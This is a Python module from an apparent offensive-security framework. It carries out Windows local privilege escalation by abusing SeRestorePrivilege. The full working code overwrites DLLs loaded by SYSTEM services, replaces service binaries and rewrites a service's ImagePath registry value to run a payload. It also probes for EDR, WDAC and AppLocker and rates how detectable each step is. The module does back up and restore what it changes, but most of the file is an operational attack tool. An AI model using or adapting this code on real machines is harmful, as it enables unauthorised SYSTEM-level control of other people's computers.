"""
winxploit.modules.escalation.token.serestore - SeRestorePrivilege Abuse
========================================================================

Abuses **SeRestorePrivilege** to write to any file or registry key
regardless of access control lists.  This enables several escalation paths:

- **DLL Overwrite** -- Replace a DLL loaded by a SYSTEM service with a
  malicious payload DLL.
- **Binary Replace** -- Replace the executable of a SYSTEM service.
- **Registry Write** -- Modify the ``ImagePath`` of a service in the
  registry to point to a payload.

Before overwriting a file, the module creates a backup copy so the
original can be restored during cleanup.

Prerequisites:
    SeRestorePrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1574.001 (Hijack Execution Flow: DLL Search Order Hijacking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_applocker_status,
    check_edr_presence,
    check_wdac_status,
)
from winxploit.utils.locale import parse_whoami_priv, sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_METHODS = ["dll_overwrite", "binary_replace", "registry_write"]


class SeRestoreAbuse(BaseModule):
    """Abuse SeRestorePrivilege to overwrite protected files or modify
    registry keys, enabling service-binary hijack or DLL replacement
    for SYSTEM-level code execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/serestore"
    description = (
        "Abuse SeRestorePrivilege to write protected files or registry "
        "keys for DLL hijack / service binary replacement"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/001/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/serestoreprivilege",
    ]
    mitre_attack = ["T1574.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeRestorePrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Modified service binary or DLL on disk",
        "Backup file created in output directory",
        "Registry modification (registry_write method)",
        "Process creation (copy, reg, sc)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Cleanup state
    _backup_path: str | None
    _original_path: str | None
    _original_registry_value: str | None
    _registry_key: str | None
    _registry_value_name: str | None

    def __init__(self) -> None:
        self._backup_path = None
        self._original_path = None
        self._original_registry_value = None
        self._registry_key = None
        self._registry_value_name = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PATH",
            description="Path to the file or registry key to overwrite",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Path to the payload file (DLL or EXE) on target",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to set as ImagePath (for registry_write method)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="METHOD",
            description="Exploitation method",
            option_type=OptionType.ENUM,
            required=True,
            default="dll_overwrite",
            choices=_METHODS,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeRestorePrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeRestorePrivilege"), None
            )
            if priv_match is None:
                return CheckResult.not_vulnerable(
                    details="SeRestorePrivilege is not present in the current token",
                )
            if not priv_match.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeRestorePrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details="SeRestorePrivilege is Enabled",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Overwrite a protected file or registry key to plant a payload."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeRestorePrivilege Abuse -- Protected Write")
        output_lines.append("=" * 70)
        output_lines.append("")

        method = self.get_option("METHOD")
        target_path = self.get_option("TARGET_PATH")
        payload_path = self.get_option("PAYLOAD_PATH")
        command = self.get_option("COMMAND")

        try:
            # Verify privilege
            output_lines.append("[*] Verifying SeRestorePrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeRestorePrivilege"), None
            )
            if priv_match is None or not priv_match.enabled:
                return ModuleResult.failure(
                    error=(
                        f"SeRestorePrivilege is not enabled "
                        f"(present={priv_match is not None})"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeRestorePrivilege is Enabled")
            output_lines.append("")

            if method == "dll_overwrite":
                result_data, method_artifacts = await self._dll_overwrite(
                    session, target_path, payload_path, output_lines
                )
            elif method == "binary_replace":
                result_data, method_artifacts = await self._binary_replace(
                    session, target_path, payload_path, output_lines
                )
            elif method == "registry_write":
                result_data, method_artifacts = await self._registry_write(
                    session, target_path, command, output_lines
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown method: {method}",
                    output="\n".join(output_lines),
                )

            artifacts.extend(method_artifacts)

            if not result_data.get("success"):
                return ModuleResult.failure(
                    error=result_data.get("error", "Unknown error"),
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeRestoreAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  WRITE COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeRestorePrivilege",
                "method": method,
                "target_path": target_path,
                "backup_path": self._backup_path,
                "result": result_data,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original file or registry value from backup."""
        success = True

        # Restore file from backup
        if self._backup_path and self._original_path:
            _, _, rc = await self._exec(
                session,
                f'copy /y "{self._backup_path}" "{self._original_path}"',
            )
            if rc != 0:
                success = False
            else:
                # Remove backup
                await self._exec(session, f'del /f /q "{self._backup_path}"')

        # Restore registry value
        if (
            self._registry_key
            and self._registry_value_name
            and self._original_registry_value is not None
        ):
            try:
                safe_original = sanitize_command_arg(self._original_registry_value)
            except ValueError:
                logger.warning(
                    "Original registry value failed sanitization, "
                    "skipping registry restore to prevent injection"
                )
                return False
            _, _, rc = await self._exec(
                session,
                f'reg add "{self._registry_key}" /v {self._registry_value_name} '
                f'/t REG_EXPAND_SZ /d "{safe_original}" /f',
            )
            if rc != 0:
                success = False

        return success

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC, and AppLocker before exploitation.

        File/DLL overwrite and registry modification are heavily monitored
        operations that EDR products and WDAC/AppLocker will detect or block.
        """
        warnings: list[str] = []

        # Check for EDR/AV products
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    "File overwrite and registry modification operations "
                    "are likely to be detected and may trigger alerts."
                )
        except Exception:
            pass

        # Check WDAC (blocks unsigned binaries from executing)
        try:
            wdac_active = await check_wdac_status(session)
            if wdac_active:
                warnings.append(
                    "WDAC (Windows Defender Application Control) is ENFORCING. "
                    "Replaced DLLs or binaries may be blocked from executing "
                    "if they are not signed or do not match CI policy."
                )
        except Exception:
            pass

        # Check AppLocker
        try:
            applocker_enabled, applocker_rules = await check_applocker_status(
                session
            )
            if applocker_enabled:
                rule_summary = ", ".join(
                    f"{k}={v}" for k, v in applocker_rules.items()
                )
                warnings.append(
                    f"AppLocker is ENFORCING (rules: {rule_summary}). "
                    "Payload execution may be blocked by DLL or Exe rules."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Method implementations
    # ======================================================================

    async def _dll_overwrite(
        self,
        session: Any,
        target_path: str,
        payload_path: str | None,
        output_lines: list[str],
    ) -> tuple[dict[str, Any], list[Artifact]]:
        """Overwrite a DLL with a payload DLL."""
        artifacts: list[Artifact] = []

        if not payload_path:
            return {"success": False, "error": "PAYLOAD_PATH is required for dll_overwrite"}, artifacts

        # Backup original DLL
        backup_path = f"{target_path}.bak"
        output_lines.append(f"[*] Backing up original DLL to {backup_path} ...")
        stdout, stderr, rc = await self._exec(
            session, f'copy /y "{target_path}" "{backup_path}"'
        )

        if rc == 0:
            output_lines.append("[+] Backup created")
            self._backup_path = backup_path
            self._original_path = target_path
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=backup_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{backup_path}"',
                    description="Backup of original DLL",
                )
            )
        else:
            output_lines.append(
                f"[!] Backup failed (file may not exist yet): "
                f"{stderr.strip() or stdout.strip()}"
            )

        # Overwrite with payload
        output_lines.append(f"[*] Overwriting {target_path} with {payload_path} ...")
        stdout, stderr, rc = await self._exec(
            session, f'copy /y "{payload_path}" "{target_path}"'
        )

        if rc != 0:
            return {
                "success": False,
                "error": f"DLL overwrite failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] DLL overwritten successfully")
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=target_path,
                action=ArtifactAction.MODIFIED,
                cleanup_command=f'copy /y "{backup_path}" "{target_path}"',
                description="Overwritten DLL with payload",
            )
        )

        return {"success": True, "overwritten": target_path}, artifacts

    async def _binary_replace(
        self,
        session: Any,
        target_path: str,
        payload_path: str | None,
        output_lines: list[str],
    ) -> tuple[dict[str, Any], list[Artifact]]:
        """Replace a service binary with a payload executable."""
        artifacts: list[Artifact] = []

        if not payload_path:
            return {"success": False, "error": "PAYLOAD_PATH is required for binary_replace"}, artifacts

        # Backup original binary
        backup_path = f"{target_path}.bak"
        output_lines.append(f"[*] Backing up original binary to {backup_path} ...")
        stdout, stderr, rc = await self._exec(
            session, f'copy /y "{target_path}" "{backup_path}"'
        )

        if rc == 0:
            output_lines.append("[+] Backup created")
            self._backup_path = backup_path
            self._original_path = target_path
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=backup_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{backup_path}"',
                    description="Backup of original service binary",
                )
            )
        else:
            output_lines.append(
                f"[!] Backup failed: {stderr.strip() or stdout.strip()}"
            )

        # Replace binary
        output_lines.append(f"[*] Replacing {target_path} with {payload_path} ...")
        stdout, stderr, rc = await self._exec(
            session, f'copy /y "{payload_path}" "{target_path}"'
        )

        if rc != 0:
            return {
                "success": False,
                "error": f"Binary replace failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] Binary replaced successfully")
        output_lines.append("[*] Restart the service to trigger execution")
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=target_path,
                action=ArtifactAction.MODIFIED,
                cleanup_command=f'copy /y "{backup_path}" "{target_path}"',
                description="Replaced service binary with payload",
            )
        )

        return {"success": True, "replaced": target_path}, artifacts

    async def _registry_write(
        self,
        session: Any,
        target_key: str,
        command: str | None,
        output_lines: list[str],
    ) -> tuple[dict[str, Any], list[Artifact]]:
        """Modify the ImagePath of a service via the registry."""
        artifacts: list[Artifact] = []

        if not command:
            return {"success": False, "error": "COMMAND is required for registry_write"}, artifacts

        # Sanitize COMMAND to prevent injection into reg add
        try:
            safe_command = sanitize_command_arg(command)
        except ValueError as exc:
            return {
                "success": False,
                "error": f"COMMAND contains unsafe characters: {exc}",
            }, artifacts

        # The target_key should be a service name or registry path
        # Normalize to a registry path if just a service name
        reg_key = f"HKLM\\System\\CurrentControlSet\\Services\\{target_key}" if "\\" not in target_key else target_key

        value_name = "ImagePath"
        self._registry_key = reg_key
        self._registry_value_name = value_name

        # Read current ImagePath for backup
        output_lines.append(f"[*] Reading current {value_name} from {reg_key} ...")
        stdout, _, rc = await self._exec(
            session, f'reg query "{reg_key}" /v {value_name}'
        )

        if rc == 0 and stdout:
            match = re.search(
                rf"{value_name}\s+REG_(?:SZ|EXPAND_SZ)\s+(.+)",
                stdout,
            )
            if match:
                self._original_registry_value = match.group(1).strip()
                output_lines.append(
                    f"[+] Current value: {self._original_registry_value}"
                )

        # Set new ImagePath
        output_lines.append(f"[*] Setting {value_name} to: {command}")
        stdout, stderr, rc = await self._exec(
            session,
            f'reg add "{reg_key}" /v {value_name} /t REG_EXPAND_SZ '
            f'/d "{safe_command}" /f',
        )

        if rc != 0:
            return {
                "success": False,
                "error": f"Registry write failed: {stderr.strip() or stdout.strip()}",
            }, artifacts

        output_lines.append("[+] Registry value modified successfully")
        output_lines.append("[*] Restart the service to trigger execution")
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{reg_key}\\{value_name}",
                action=ArtifactAction.MODIFIED,
                cleanup_command=(
                    f'reg add "{reg_key}" /v {value_name} /t REG_EXPAND_SZ '
                    f'/d "{self._original_registry_value}" /f'
                    if self._original_registry_value
                    else None
                ),
                description=f"Service ImagePath modified to: {command}",
            )
        )

        return {"success": True, "registry_key": reg_key, "new_value": command}, artifacts

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

